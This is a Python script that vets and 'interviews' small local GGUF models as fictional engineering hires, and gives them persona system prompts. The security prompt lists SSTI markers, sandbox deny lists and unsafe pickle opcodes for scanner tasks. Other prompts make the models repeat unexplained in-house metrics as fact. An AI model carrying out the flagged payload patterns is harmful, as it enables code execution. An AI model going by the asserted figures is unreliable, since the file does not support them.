#!/usr/bin/env python3
"""Nuclide Research Engineering Team Recruiting, Executable Vetting, Training & Graduation Suite.

Recruiter: Marianne Moore (Technical Recruiter & Talent Operations, Nuclide Research)
Reports To: Nicholas Michael Kloster (CEO & Founder) & J.W. Dawson (Principal Research Engineer & Chief of Staff)
Headquarters (Local Only): Building 3514, Office 202, Kansas City, Missouri 64111

Pipeline Stages (all pre-registered & SHA-384 sealed):
  1. download_and_vet: Download compact cross-family HF engineering GGUFs, run zero-token
     pre-load `supply_chain_vet` (Risk A + Layer 1, 0 criticals required), import into
     Ollama, and verify chat templates before interviewing.
  2. interview: Freeze `ENG_INTERVIEW_PREREGISTRATION.json` (SHA-384), run executable
     Round-1 technical interviews across 4 roles x 4 distinct vendor families (16 slots)
     using real gcc -std=c99 -Wall -Wextra -Werror -fsanitize=address,undefined,
     sandboxed python3, node, and HTML/XML/CSS CSP harnesses. Select top 2 distinct
     vendor families per role (8 finalists).
  3. train_and_graduate: Run Before (stock) vs After (course + F16 LoRA where Q4_0
     trainable) disjoint held-out executable final exams (4 unseen tasks per role),
     compute exact two-sided McNemar p-values, onboard unique staff names & KC HQ
     address, verify 8/8 live KC HQ recall, and seal `ENG_HIRING_DOSSIER.json`.

Constitutional scope: advisory_only=True, clinical_action_authorized=False,
cure_claim=False, wet_lab_validation_required=True, sentience_claimed=False,
zoe_clone_claimed=False, l5_agi_qualified=False.
"""
from __future__ import annotations

import ast
from datetime import datetime, timezone
import hashlib
from html.parser import HTMLParser
import json
import math
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tempfile
import time
from typing import Any, Callable, Dict, List, Optional, Sequence, Tuple
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET

REPO_ROOT = Path("/home/cowboy/research/LLM-Research-Dashboard")
SRC_DIR = REPO_ROOT / "src"
if str(SRC_DIR) not in sys.path:
    sys.path.insert(0, str(SRC_DIR))

from caustic.ccpm_kernel import canonical_sha384, constitutional_metadata  # noqa: E402
from caustic.gguf_patch import file_sha384  # noqa: E402
from caustic.supply_chain_vet import (  # noqa: E402
    scan_gguf_supply_chain,
    scan_model_directory_load_risk,
)

HIRING_ROOT = Path("/home/cowboy/.local/share/gem-bicameral-os/models/hiring")
ENG_CANDIDATES_DIR = HIRING_ROOT / "eng_candidates"
COHORT1_CANDIDATES_DIR = HIRING_ROOT / "candidates"
EDITORIAL_CANDIDATES_DIR = Path("/home/cowboy/.local/share/gem-bicameral-os/models/editorial_recruiting/candidates")

ENG_VET_RECEIPT = HIRING_ROOT / "ENG_PRELOAD_VET_RECEIPT.json"
ENG_PREREG_PATH = HIRING_ROOT / "ENG_INTERVIEW_PREREGISTRATION.json"
ENG_R1_CHECKPOINT = HIRING_ROOT / "ENG_ROUND1_CHECKPOINT.json"
ENG_R1_REPORT = HIRING_ROOT / "ENG_ROUND1_INTERVIEW_REPORT.json"
ENG_GRAD_CHECKPOINT = HIRING_ROOT / "ENG_GRAD_CHECKPOINT.json"
ENG_DOSSIER_PATH = HIRING_ROOT / "ENG_HIRING_DOSSIER.json"

OLLAMA_API = "http://127.0.0.1:11434"
NUCLIDE_HQ_ADDRESS = "Building 3514, Office 202, Kansas City, Missouri 64111"

EXISTING_STAFF_NAMES = {
    "nicholas michael kloster", "nick kloster", "j.w. dawson", "jw dawson",
    "fred b. millet", "fred millet", "marianne moore",
    "lena cho", "aria chen", "nora hale", "miles bennett",
    "sam reed", "owen mercer", "harriet cross", "julian aldridge",
    "gem", "zoe", "nuclide", "nuclide research", "clara", "eliza", "lauren",
}

BANNED_PROSE_PATTERNS: List[Tuple[str, re.Pattern[str]]] = [
    ("em_dash", re.compile(r"\u2014")),
    ("hype_revolutionary", re.compile(r"\b(revolutionary|game[- ]changing|groundbreaking|unleash|seamlessly|disruptive|magic|unprecedented)\b", re.I)),
    ("gem_dashboard_prose", re.compile(r"\bGEM Dashboard\b")),
    ("informal_bluff", re.compile(r"\b(confident bluff|phantom bluff|bluffing|safety stop|flip autopsy)\b", re.I)),
    ("cure_claim", re.compile(r"\b(cures? cancer|clinical diagnosis|medical treatment|100% backdoor[- ]free|guarantees? zero backdoors)\b", re.I)),
]

# Explicit chat templates for GGUFs whose embedded GGUF template is missing or bare
EXPLICIT_TEMPLATES: Dict[str, str] = {
    "llama3": (
        'TEMPLATE """{{- if .System }}<|start_header_id|>system<|end_header_id|>\n\n{{ .System }}<|eot_id|>{{- end }}'
        '{{- range .Messages }}<|start_header_id|>{{ .Role }}<|end_header_id|>\n\n{{ .Content }}<|eot_id|>{{- end }}'
        '<|start_header_id|>assistant<|end_header_id|>\n\n"""\n'
        'PARAMETER stop "<|eot_id|>"\n'
        'PARAMETER stop "<|end_of_text|>"\n'
    ),
    "chatml": (
        'TEMPLATE """{{- if .System }}<|im_start|>system\n{{ .System }}<|im_end|>\n{{- end }}'
        '{{- range .Messages }}<|im_start|>{{ .Role }}\n{{ .Content }}<|im_end|>\n{{- end }}'
        '<|im_start|>assistant\n"""\n'
        'PARAMETER stop "<|im_end|>"\n'
    ),
}

# 12 distinct open-weight GGUF candidates across 4 engineering roles (4 distinct families per role)
CANDIDATE_SPECS: Dict[str, Dict[str, Any]] = {
    "eng-qwen25-coder-3b": {
        "id": "eng-qwen25-coder-3b",
        "hf_repo": "unsloth/Qwen2.5-Coder-3B-Instruct-GGUF",
        "filename": "Qwen2.5-Coder-3B-Instruct-Q4_K_M.gguf",
        "family": "alibaba_qwen_coder",
        "license": "apache-2.0",
        "param_label": "3.09B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-eng-qwen25-coder-3b",
        "f16_lora_capable": False,
        "local_existing": None,
    },
    "eng-qwen25-coder-15b-q4": {
        "id": "eng-qwen25-coder-15b-q4",
        "hf_repo": "bartowski/Qwen2.5-Coder-1.5B-Instruct-GGUF",
        "filename": "Qwen2.5-Coder-1.5B-Instruct-Q4_0.gguf",
        "family": "alibaba_qwen_coder",
        "license": "apache-2.0",
        "param_label": "1.54B",
        "quant": "Q4_0",
        "ollama_tag": "cand-eng-qwen25-coder-15b-q4",
        "f16_lora_capable": True,
        "hf_pytorch_id": "Qwen/Qwen2.5-Coder-1.5B-Instruct",
        "permute_llama_qk": False,
        "local_existing": None,
    },
    "eng-yi-coder-15b": {
        "id": "eng-yi-coder-15b",
        "hf_repo": "bartowski/Yi-Coder-1.5B-Chat-GGUF",
        "filename": "Yi-Coder-1.5B-Chat-Q4_K_M.gguf",
        "family": "01ai_yi_coder",
        "license": "apache-2.0",
        "param_label": "1.48B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-eng-yi-coder-15b",
        "f16_lora_capable": False,
        "local_existing": None,
    },
    "eng-granite-33-2b": {
        "id": "eng-granite-33-2b",
        "hf_repo": "ibm-granite/granite-3.3-2b-instruct-GGUF",
        "filename": "granite-3.3-2b-instruct-Q4_K_M.gguf",
        "family": "ibm_granite33",
        "license": "apache-2.0",
        "param_label": "2.53B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-eng-granite-33-2b",
        "f16_lora_capable": False,
        "local_existing": None,
    },
    "eng-opencoder-15b": {
        "id": "eng-opencoder-15b",
        "hf_repo": "lmstudio-community/OpenCoder-1.5B-Instruct-GGUF",
        "filename": "OpenCoder-1.5B-Instruct-Q4_K_M.gguf",
        "family": "opencoder",
        "license": "opencoder-open",
        "param_label": "1.61B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-eng-opencoder-15b",
        "f16_lora_capable": False,
        "local_existing": None,
    },
    "eng-deepseek-r1-15b": {
        "id": "eng-deepseek-r1-15b",
        "hf_repo": "unsloth/DeepSeek-R1-Distill-Qwen-1.5B-GGUF",
        "filename": "DeepSeek-R1-Distill-Qwen-1.5B-Q4_K_M.gguf",
        "family": "deepseek_r1_distill",
        "license": "apache-2.0",
        "param_label": "1.78B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-eng-deepseek-r1-15b",
        "f16_lora_capable": False,
        "local_existing": None,
    },
    "eng-foundation-sec-8b": {
        "id": "eng-foundation-sec-8b",
        "hf_repo": "fdtn-ai/Foundation-Sec-1.1-8B-Instruct-Q4_K_M-GGUF",
        "filename": "foundation-sec-1.1-8b-instruct-q4_k_m.gguf",
        "family": "cisco_foundation_sec",
        "license": "cisco-foundation-sec-apache-llama31",
        "param_label": "8.03B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-eng-foundation-sec-8b",
        "f16_lora_capable": False,
        "local_existing": None,
        "fallback_template": "llama3",
    },
    "eng-granite-42-html": {
        "id": "eng-granite-42-html",
        "hf_repo": "wesjos/granite-4.2-3b-HTML-GGUF",
        "filename": "granite-4.2-3b-HTML.Q4_K_M.gguf",
        "family": "ibm_granite42_html",
        "license": "apache-2.0",
        "param_label": "3.1B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-eng-granite-42-html",
        "f16_lora_capable": False,
        "local_existing": None,
    },
    # Reused verified local Hugging Face GGUFs (different vendor families)
    "eng-phi4-mini": {
        "id": "eng-phi4-mini",
        "hf_repo": "unsloth/Phi-4-mini-instruct-GGUF",
        "filename": "Phi-4-mini-instruct-Q4_K_M.gguf",
        "family": "microsoft_phi4",
        "license": "mit",
        "param_label": "3.84B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-phi4-mini",
        "f16_lora_capable": False,
        "local_existing": str(COHORT1_CANDIDATES_DIR / "Phi-4-mini-instruct-Q4_K_M.gguf"),
    },
    "eng-qwen3-4b": {
        "id": "eng-qwen3-4b",
        "hf_repo": "unsloth/Qwen3-4B-Instruct-2507-GGUF",
        "filename": "Qwen3-4B-Instruct-2507-Q4_K_M.gguf",
        "family": "alibaba_qwen3",
        "license": "apache-2.0",
        "param_label": "4.02B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-qwen3-4b",
        "f16_lora_capable": False,
        "local_existing": str(COHORT1_CANDIDATES_DIR / "Qwen3-4B-Instruct-2507-Q4_K_M.gguf"),
    },
    "eng-gemma3-4b": {
        "id": "eng-gemma3-4b",
        "hf_repo": "unsloth/gemma-3-4b-it-GGUF",
        "filename": "gemma-3-4b-it-Q4_K_M.gguf",
        "family": "google_gemma3",
        "license": "gemma",
        "param_label": "3.88B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-eng-gemma3-4b",
        "f16_lora_capable": False,
        "local_existing": str(EDITORIAL_CANDIDATES_DIR / "ed_gemma3_4b" / "gemma-3-4b-it-Q4_K_M.gguf"),
    },
    "eng-llama32-3b": {
        "id": "eng-llama32-3b",
        "hf_repo": "bartowski/Llama-3.2-3B-Instruct-GGUF",
        "filename": "Llama-3.2-3B-Instruct-Q4_0.gguf",
        "family": "meta_llama32",
        "license": "llama3.2",
        "param_label": "3.21B",
        "quant": "Q4_0",
        "ollama_tag": "cand-llama32-3b",
        "f16_lora_capable": False,
        "local_existing": str(COHORT1_CANDIDATES_DIR / "Llama-3.2-3B-Instruct-Q4_0.gguf"),
    },
    "eng-ministral3-3b": {
        "id": "eng-ministral3-3b",
        "hf_repo": "mistralai/Ministral-3-3B-Instruct-2512-GGUF",
        "filename": "Ministral-3-3B-Instruct-2512-Q4_K_M.gguf",
        "family": "mistral_ministral3",
        "license": "apache-2.0",
        "param_label": "3.4B",
        "quant": "Q4_K_M",
        "ollama_tag": "cand-eng-ministral3-3b",
        "f16_lora_capable": False,
        "local_existing": str(EDITORIAL_CANDIDATES_DIR / "ed_ministral3_3b" / "Ministral-3-3B-Instruct-2512-Q4_K_M.gguf"),
    },
}

ROLE_CONFIG: Dict[str, Dict[str, Any]] = {
    "eng_sys": {
        "title": "Systems & Kernel Engineer",
        "department": "Systems & Kernel Engineering",
        "reports_to": "Nicholas Michael Kloster (CEO & Founder) & J.W. Dawson (Principal Research Engineer & Chief of Staff)",
        "tag_prefix": "gem-eng-sys",
        "candidates": [
            "eng-qwen25-coder-3b",
            "eng-yi-coder-15b",
            "eng-granite-33-2b",
            "eng-opencoder-15b",
        ],
    },
    "eng_ml": {
        "title": "ML & Calibration Engineer",
        "department": "ML & Calibration Engineering",
        "reports_to": "Nicholas Michael Kloster (CEO & Founder) & J.W. Dawson (Principal Research Engineer & Chief of Staff)",
        "tag_prefix": "gem-eng-ml",
        "candidates": [
            "eng-qwen25-coder-15b-q4",
            "eng-deepseek-r1-15b",
            "eng-phi4-mini",
            "eng-gemma3-4b",
        ],
    },
    "eng_sec": {
        "title": "AI Security & Verification Engineer",
        "department": "AI Security & Verification Engineering",
        "reports_to": "Nicholas Michael Kloster (CEO & Founder) & J.W. Dawson (Principal Research Engineer & Chief of Staff)",
        "tag_prefix": "gem-eng-sec",
        "candidates": [
            "eng-foundation-sec-8b",
            "eng-qwen3-4b",
            "eng-granite-33-2b",
            "eng-phi4-mini",
        ],
    },
    "eng_ui": {
        "title": "Desktop & Frontend Engineer",
        "department": "Desktop & Frontend Engineering",
        "reports_to": "Nicholas Michael Kloster (CEO & Founder) & J.W. Dawson (Principal Research Engineer & Chief of Staff)",
        "tag_prefix": "gem-eng-ui",
        "candidates": [
            "eng-granite-42-html",
            "eng-qwen25-coder-3b",
            "eng-gemma3-4b",
            "eng-llama32-3b",
        ],
        "fallback_candidate": "eng-ministral3-3b",
    },
}


# =============================================================================
# Role Engineering Courses (v2 Zero-Exemplar-Bleed Design)
# =============================================================================
ROLE_COURSES: Dict[str, Dict[str, Any]] = {
    "eng_sys": {
        "course_name": "Nuclide Systems & Synchronous C99 Kernel Course v1",
        "system_prompt": (
            "You are a Systems & Kernel Engineer at Nuclide Research, reporting to CEO Nicholas Michael Kloster "
            "and Chief of Staff J.W. Dawson.\n"
            f"COMPANY DIRECTORY: Nuclide Research HQ is located at {NUCLIDE_HQ_ADDRESS}. "
            "CEO & Founder: Nicholas Michael Kloster. Technical Recruiter: Marianne Moore.\n\n"
            "CORE C99 & KERNEL ENGINEERING STANDARDS:\n"
            "1. Zero-Heap C99 Only: NEVER call malloc, calloc, realloc, or free. Use stack variables, fixed-size arrays, "
            "and caller-provided buffers with explicit NULL and bounds checks.\n"
            "2. Strict Compilation Hygiene: Every C99 function must compile cleanly under "
            "`gcc -std=c99 -Wall -Wextra -Werror -fsanitize=address,undefined` with zero unused parameters, zero signed-overflow UB, "
            "and exact requested function signature. Include `<stddef.h>` and `<stdint.h>` when needed, and NEVER write a `main()` "
            "function when asked to implement only a library function.\n"
            "3. Halbwachs Synchronous Discipline: Put an explicit `pre(state)` unit delay on every feedback latch. "
            "Compute output from the prior state before updating state. Avoid dynamic loops and unbounded recursion.\n"
            "4. Constant-Time & Overflow Safety: For digest comparison, XOR every byte into an unsigned accumulator with zero early return inside loops. "
            "For fixed-point / byte-size arithmetic, guard against `UINT32_MAX` overflow using `uint64_t` or pre-division checks.\n"
            "5. Output Format: When asked for C99 code, return ONLY one fenced ```c code block containing the required includes and function. "
            "For prose specs, use Frontier AI Lab terminology (GEM, never 'GEM Dashboard'; zero U+2014 em dashes; zero hype; zero invented numbers; "
            "state exact facts: 11 zero-heap C99 modules, 0.38 us Core 3 verification, 512 MiB fixed slots, 12 live local models with zero swap, "
            "gamma_ID = 0, and advisory_only / non-clinical scope)."
        ),
    },
    "eng_ml": {
        "course_name": "Nuclide ML, Distributional Geometry & Calibration Course v1",
        "system_prompt": (
            "You are an ML & Calibration Engineer at Nuclide Research, reporting to CEO Nicholas Michael Kloster "
            "and Chief of Staff J.W. Dawson.\n"
            f"COMPANY DIRECTORY: Nuclide Research HQ is located at {NUCLIDE_HQ_ADDRESS}. "
            "CEO & Founder: Nicholas Michael Kloster. Technical Recruiter: Marianne Moore.\n\n"
            "CORE MATHEMATICAL & PYTHON IMPLEMENTATION STANDARDS:\n"
            "1. Exact Kloster Distributional Operators:\n"
            "   - Accessible Volume: A_tau(p) = |{x : p(x) > tau}| uses STRICT inequality `>` (entries equal to tau do NOT count).\n"
            "   - Quartic Sharpness: Phi_4(p) = M_4^(1/4) = (sum_x p(x)^4)^(1/4).\n"
            "   - Jensen-Shannon Divergence (base-2 bits): JS(p,q) = 0.5*KL(p||m) + 0.5*KL(q||m), m = 0.5*(p+q), convention 0*log2(0) = 0.\n"
            "   - Exact Two-Sided McNemar p-value: if n01+n10 == 0 return 1.0; else min(1.0, 2.0 * sum(math.comb(n, k) for k in range(0, min(n01,n10)+1)) / (2**n)).\n"
            "   - Capped Simplex Projection: find Lagrange shift mu via binary search so sum(min(max(s - mu, 0.0), tau_max)) == 1.0 (raise ValueError if len(scores)*tau_max < 1.0).\n"
            "   - Holm-Bonferroni: sort p-values ascending with original indices; reject sorted rank k iff p_(k) <= alpha/(m-k), STOP at first failure.\n"
            "2. Safe Pure Python Code: Use only safe standard library (`math`) or `numpy`. NEVER import `os`, `sys`, `subprocess`, `open`, `eval`, or `exec`. "
            "Validate inputs and raise `ValueError` where specified.\n"
            "3. Counterexample F14 & Epistemic Axiom: Naive 4-bit Q4_0 re-quantization destroys small LoRA deltas (cos ~ 0.07), while mixed-precision Q4_0+F16 preserves "
            "cosine similarity >= 0.996. Always enforce `measurement != evidence != belief update != action`, `Overconfident Error` (Phi_4 >= 0.85), "
            "`Multi-Modal Support` (A_tau >= 2), `Selective Abstention`, `gamma_ID = 0`, and `advisory_only` non-clinical scope.\n"
            "4. Output Format: When asked for Python code, return ONLY one fenced ```python code block implementing the exact requested function signature. "
            "For prose, use zero U+2014 em dashes, zero hype, zero invented numbers, and never write 'GEM Dashboard'."
        ),
    },
    "eng_sec": {
        "course_name": "Nuclide AI Security, Supply-Chain Vetting & Formal Verification Course v1",
        "system_prompt": (
            "You are an AI Security & Verification Engineer at Nuclide Research, reporting to CEO Nicholas Michael Kloster "
            "and Chief of Staff J.W. Dawson.\n"
            f"COMPANY DIRECTORY: Nuclide Research HQ is located at {NUCLIDE_HQ_ADDRESS}. "
            "CEO & Founder: Nicholas Michael Kloster. Technical Recruiter: Marianne Moore.\n\n"
            "CORE SECURITY & VERIFICATION STANDARDS:\n"
            "1. Zero-False-Negative / Zero-False-Positive Detectors: When implementing Python security scanners, handle malformed inputs safely (catch exceptions and fail CLOSED by returning False or a violation tag).\n"
            "   - Pickle vetting (`pickletools.genops`): reject ANY dangerous opcode (`GLOBAL`, `STACK_GLOBAL`, `REDUCE`, `INST`, `OBJ`, `NEWOBJ`, `NEWOBJ_EX`, `BUILD`, `EXT1`, `EXT2`, `EXT4`) and reject corrupt bytes.\n"
            "   - Jinja SSTI vetting: flag `__class__`, `__mro__`, `__subclasses__`, `__globals__`, `cycler`, `lipsum`, `os.popen`, `subprocess`, `import` while passing clean chat templates.\n"
            "   - AST sandbox (`ast.parse` + `ast.walk`): reject syntax errors, forbidden imports (`os`, `sys`, `subprocess`, `socket`, `urllib`, `requests`, `shutil`, `pathlib`, `ctypes`, `pickle`, `importlib`), and forbidden calls (`eval`, `exec`, `compile`, `__import__`, `open`).\n"
            "   - SHA-384 chain verification: require non-empty list, exact genesis `prev_hash == '0'*96`, consecutive linkage `rec['prev_hash'] == prev`, and `hashlib.sha384((prev_hash + '|' + payload).encode('utf-8')).hexdigest() == rec['hash']`.\n"
            "   - Loopback URL guard (`urllib.parse.urlparse`): allow ONLY `http`/`https`, reject `@` / `parsed.username` / `parsed.password`, and allow ONLY `parsed.hostname in ('127.0.0.1', 'localhost', '::1')`.\n"
            "2. Honest Threat Boundaries: Under Operational Metacognition Theorem 1 (`gamma_ID = 0`) and Counterexamples F29 (benign 85.9% vs sleeper 90.8% top-8 SVD overlap) and F30 (0% pre-deploy unguessable nonce trigger), static scans NEVER prove a model is 100% backdoor-free. "
            "GEM pairs 0-token pre-load vetting (`supply_chain_vet` Risk A/B) with live Cross-Family Tool VPIN (`1.0000 AUROC`) and Pre-Execution Dominator CLR blocking, sealed into an Immutable Record (SHA-384).\n"
            "3. Output Format: When asked for Python code, return ONLY one fenced ```python code block with the exact function signature. "
            "For prose, use zero U+2014 em dashes, zero hype, zero invented numbers, never write 'GEM Dashboard', and maintain advisory_only non-clinical scope."
        ),
    },
    "eng_ui": {
        "course_name": "Nuclide Desktop & Zero-CDN Strict-CSP Frontend Engineering Course v1",
        "system_prompt": (
            "You are a Desktop & Frontend Engineer at Nuclide Research, reporting to CEO Nicholas Michael Kloster "
            "and Chief of Staff J.W. Dawson.\n"
            f"COMPANY DIRECTORY: Nuclide Research HQ is located at {NUCLIDE_HQ_ADDRESS}. "
            "CEO & Founder: Nicholas Michael Kloster. Technical Recruiter: Marianne Moore.\n\n"
            "CORE DESKTOP & FRONTEND STANDARDS (THE RULE OF 3 & STRICT CSP):\n"
            "1. Strict Zero-CDN & Strict CSP: NEVER use inline `style=` attributes, NEVER emit `<style>` tags inside HTML/SVG fragments, "
            "NEVER use inline `on*=` attributes (`onclick=`, `onload=`, etc.), NEVER use `innerHTML`, `eval`, or `document.write`, "
            "and NEVER reference external `http://` or `https://` CDNs.\n"
            "2. Visual & Geometric Invariants:\n"
            "   - Canonical ASCII brand wordmark: `Nuclide Research |||`.\n"
            "   - Obsidian Dark `#0B0B0D` background + 3 optical colors (Blue, Black/White, Pink) + motto `Inspect · Operate · Secure`.\n"
            "   - Fibonacci-triadic integer grid: `--r3-triad: 24px`, `--rail-max: 1320px`, line-height `1.618`, touch targets `min-height: 44px; min-width: 44px`.\n"
            "   - ZERO `<ellipse>` elements in SVG (use `<rect>`, `<circle>`, `<path>`, `<line>`, `<text>`). ZERO `U+2014` em dashes.\n"
            "   - NEVER write 'GEM Dashboard' (always write `GEM`). Google Sites single-file embeds must stay `< 485 KB` with `atari_iframe_y == 0`.\n"
            "   - Desktop UI tabs follow Frontier AI Lab names: `Diagnostics`, `Traces`, `Evals` across Linux GTK3/Cairo, macOS Swift, and Windows WPF.\n"
            "3. Output Format: When asked for HTML, CSS, SVG, JavaScript, or Python code, return ONLY one cleanly fenced code block matching the exact contract. "
            "For prose, use zero U+2014 em dashes, zero hype, zero invented numbers, and state advisory_only / non-clinical scope."
        ),
    },
}


# =============================================================================
# Utility Helpers (Ollama HTTP, Code Extraction, Exact McNemar)
# =============================================================================
def strip_think_blocks(text: str) -> str:
    """Strip <think>...</think> reasoning blocks cleanly (including unclosed think tails if code follows)."""
    cleaned = re.sub(r"<think>.*?</think>", "", text, flags=re.S | re.I).strip()
    if "<think>" in cleaned.lower() and "```" in cleaned:
        idx = cleaned.find("```")
        cleaned = cleaned[idx:].strip()
    return cleaned


def extract_code_block(text: str, preferred_langs: Sequence[str] = ()) -> str:
    """Extract the first matching fenced code block, or clean fallback body."""
    cleaned = strip_think_blocks(text)
    matches = list(re.finditer(r"```([a-zA-Z0-9_+-]*)\s*\n(.*?)```", cleaned, flags=re.S))
    if matches:
        for lang in preferred_langs:
            for m in matches:
                if m.group(1).strip().lower() == lang.lower():
                    return m.group(2).strip()
        return matches[0].group(2).strip()
    # Unclosed fence fallback
    m2 = re.search(r"```[a-zA-Z0-9_+-]*\s*\n(.*)", cleaned, flags=re.S)
    if m2:
        return m2.group(1).strip()
    return cleaned.strip()


def exact_mcnemar_p(wins_01: int, regressions_10: int) -> float:
    n = wins_01 + regressions_10
    if n == 0:
        return 1.0
    k = min(wins_01, regressions_10)
    tail = sum(math.comb(n, i) for i in range(0, k + 1)) / (2**n)
    return round(min(1.0, 2.0 * tail), 6)


LLAMA_SERVER_BIN = "/usr/local/lib/ollama/llama-server"
LLAMA_SERVER_LIB = "/usr/local/lib/ollama"
LLAMA_LOCAL_PORT = 18799


class LocalLlamaRunner:
    """Dedicated local llama-server runner for a single GGUF (avoids Ollama 3-slot queue starvation)."""

    def __init__(self, gguf_path: Path, *, cid: str = "", chat_template: Optional[str] = None, port: int = LLAMA_LOCAL_PORT) -> None:
        self.gguf_path = Path(gguf_path)
        self.cid = cid
        self.chat_template = chat_template
        self.port = port
        self.proc: Optional[subprocess.Popen[bytes]] = None

    def __enter__(self) -> "LocalLlamaRunner":
        env = dict(os.environ)
        env["LD_LIBRARY_PATH"] = LLAMA_SERVER_LIB + (":" + env["LD_LIBRARY_PATH"] if env.get("LD_LIBRARY_PATH") else "")
        cmd = [
            LLAMA_SERVER_BIN,
            "--model", str(self.gguf_path),
            "--host", "127.0.0.1",
            "--port", str(self.port),
            "-c", "2048",
            "-t", "4",
            "--no-webui",
            "--offline",
        ]
        if self.chat_template:
            cmd.extend(["--chat-template", self.chat_template])
        else:
            cmd.append("--jinja")
        self.proc = subprocess.Popen(cmd, env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        t0 = time.perf_counter()
        ready = False
        for _ in range(180):
            if self.proc.poll() is not None:
                break
            try:
                with urllib.request.urlopen(f"http://127.0.0.1:{self.port}/health", timeout=2) as r:
                    if r.status == 200:
                        ready = True
                        break
            except Exception:
                time.sleep(0.5)
        if not ready:
            self.__exit__(None, None, None)
            raise RuntimeError(f"llama-server failed to start for {self.gguf_path} (template={self.chat_template})")
        print(f"   [llama-server] {self.gguf_path.name} ready in {time.perf_counter()-t0:.1f}s", flush=True)
        return self

    def __exit__(self, exc_type: Any, exc: Any, tb: Any) -> None:
        if self.proc is not None:
            try:
                self.proc.terminate()
                self.proc.wait(timeout=10)
            except Exception:
                try:
                    self.proc.kill()
                except Exception:
                    pass
            self.proc = None

    def chat(
        self,
        prompt: str,
        *,
        system_prompt: Optional[str] = None,
        max_tokens: int = 240,
        temperature: float = 0.0,
        timeout: int = 240,
    ) -> Tuple[str, float]:
        messages: List[Dict[str, str]] = []
        if system_prompt:
            messages.append({"role": "system", "content": system_prompt})
        messages.append({"role": "user", "content": prompt})
        body: Dict[str, Any] = {
            "model": "local",
            "messages": messages,
            "temperature": temperature,
            "max_tokens": max_tokens,
            "seed": 42,
        }
        if "granite-42" in self.cid:
            body["chat_template_kwargs"] = {"enable_thinking": False}
        data = json.dumps(body).encode("utf-8")
        req = urllib.request.Request(
            f"http://127.0.0.1:{self.port}/v1/chat/completions",
            data=data,
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        t0 = time.perf_counter()
        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                raw = json.loads(resp.read().decode("utf-8"))
            dt = round(time.perf_counter() - t0, 3)
            msg = (raw.get("choices") or [{}])[0].get("message") or {}
            content = str(msg.get("content") or "")
            if not content.strip() and msg.get("reasoning_content"):
                content = str(msg.get("reasoning_content") or "")
            return content, dt
        except Exception as exc:
            dt = round(time.perf_counter() - t0, 3)
            return f"__OLLAMA_ERROR__: {exc}", dt


def _runner_template_for(cid: str) -> Optional[str]:
    if cid == "eng-foundation-sec-8b":
        return "llama3"
    if cid in ("eng-opencoder-15b", "eng-yi-coder-15b"):
        return "chatml"
    return None


def ollama_unload(tag: str) -> None:
    payload = json.dumps({"model": tag, "messages": [], "keep_alive": 0}).encode("utf-8")
    req = urllib.request.Request(f"{OLLAMA_API}/api/chat", data=payload, headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            resp.read()
    except Exception:
        pass


def ollama_chat(
    tag: str,
    prompt: str,
    *,
    system_override: Optional[str] = None,
    num_predict: int = 320,
    temperature: float = 0.0,
    timeout: int = 420,
) -> Tuple[str, float]:
    messages: List[Dict[str, str]] = []
    if system_override:
        messages.append({"role": "system", "content": system_override})
    messages.append({"role": "user", "content": prompt})
    body: Dict[str, Any] = {
        "model": tag,
        "messages": messages,
        "stream": True,
        "keep_alive": "3m",
        "options": {
            "temperature": temperature,
            "num_predict": num_predict,
            "seed": 42,
            "num_ctx": 2048,
            "num_thread": 4,
        },
    }
    if "granite-42" in tag or "eng-ui" in tag:
        body["think"] = False
    data = json.dumps(body).encode("utf-8")
    last_err = ""
    t_start = time.perf_counter()
    for attempt in range(2):
        req = urllib.request.Request(f"{OLLAMA_API}/api/chat", data=data, headers={"Content-Type": "application/json"}, method="POST")
        t0 = time.perf_counter()
        try:
            content_parts: List[str] = []
            thinking_parts: List[str] = []
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                for raw_line in resp:
                    line = raw_line.decode("utf-8", errors="replace").strip()
                    if not line:
                        continue
                    chunk = json.loads(line)
                    msg = chunk.get("message") or {}
                    if msg.get("content"):
                        content_parts.append(str(msg["content"]))
                    if msg.get("thinking"):
                        thinking_parts.append(str(msg["thinking"]))
                    if chunk.get("done"):
                        break
            dt = round(time.perf_counter() - t0, 3)
            content = "".join(content_parts)
            if not content.strip() and thinking_parts:
                content = "".join(thinking_parts)
            return content, dt
        except Exception as exc:
            last_err = str(exc)
            if attempt == 0:
                time.sleep(3)
                continue
    dt = round(time.perf_counter() - t_start, 3)
    return f"__OLLAMA_ERROR__: {last_err}", dt


def check_prose_hygiene(text: str, required_keywords: Sequence[Tuple[str, str]], min_words: int = 45, max_words: int = 140) -> Dict[str, Any]:
    clean = strip_think_blocks(text)
    words = len(re.findall(r"\b[\w\-\.\|]+\b", clean))
    violations: List[str] = []
    em_dashes = clean.count("\u2014")
    for lbl, pat in BANNED_PROSE_PATTERNS:
        if pat.search(clean):
            violations.append(f"banned:{lbl}")
    kw_hits = 0
    missing: List[str] = []
    for lbl, rx in required_keywords:
        if re.search(rx, clean, flags=re.I):
            kw_hits += 1
        else:
            missing.append(lbl)
    len_ok = (min_words <= words <= max_words)
    if not len_ok:
        violations.append(f"word_count:{words}_not_in_{min_words}..{max_words}")
    kw_frac = kw_hits / max(1, len(required_keywords))
    score = round(max(0.0, 100.0 * kw_frac - 15.0 * len([v for v in violations if v.startswith("banned:")]) - (10.0 if not len_ok else 0.0)), 2)
    passed = (kw_hits == len(required_keywords)) and len([v for v in violations if v.startswith("banned:")]) == 0 and len_ok
    return {
        "pass": passed,
        "score": score,
        "words": words,
        "em_dashes": em_dashes,
        "missing": missing,
        "violations": violations,
    }


# =============================================================================
# Real Executable Verification Harnesses (GCC C99 / Python3 / Security / Node+CSP)
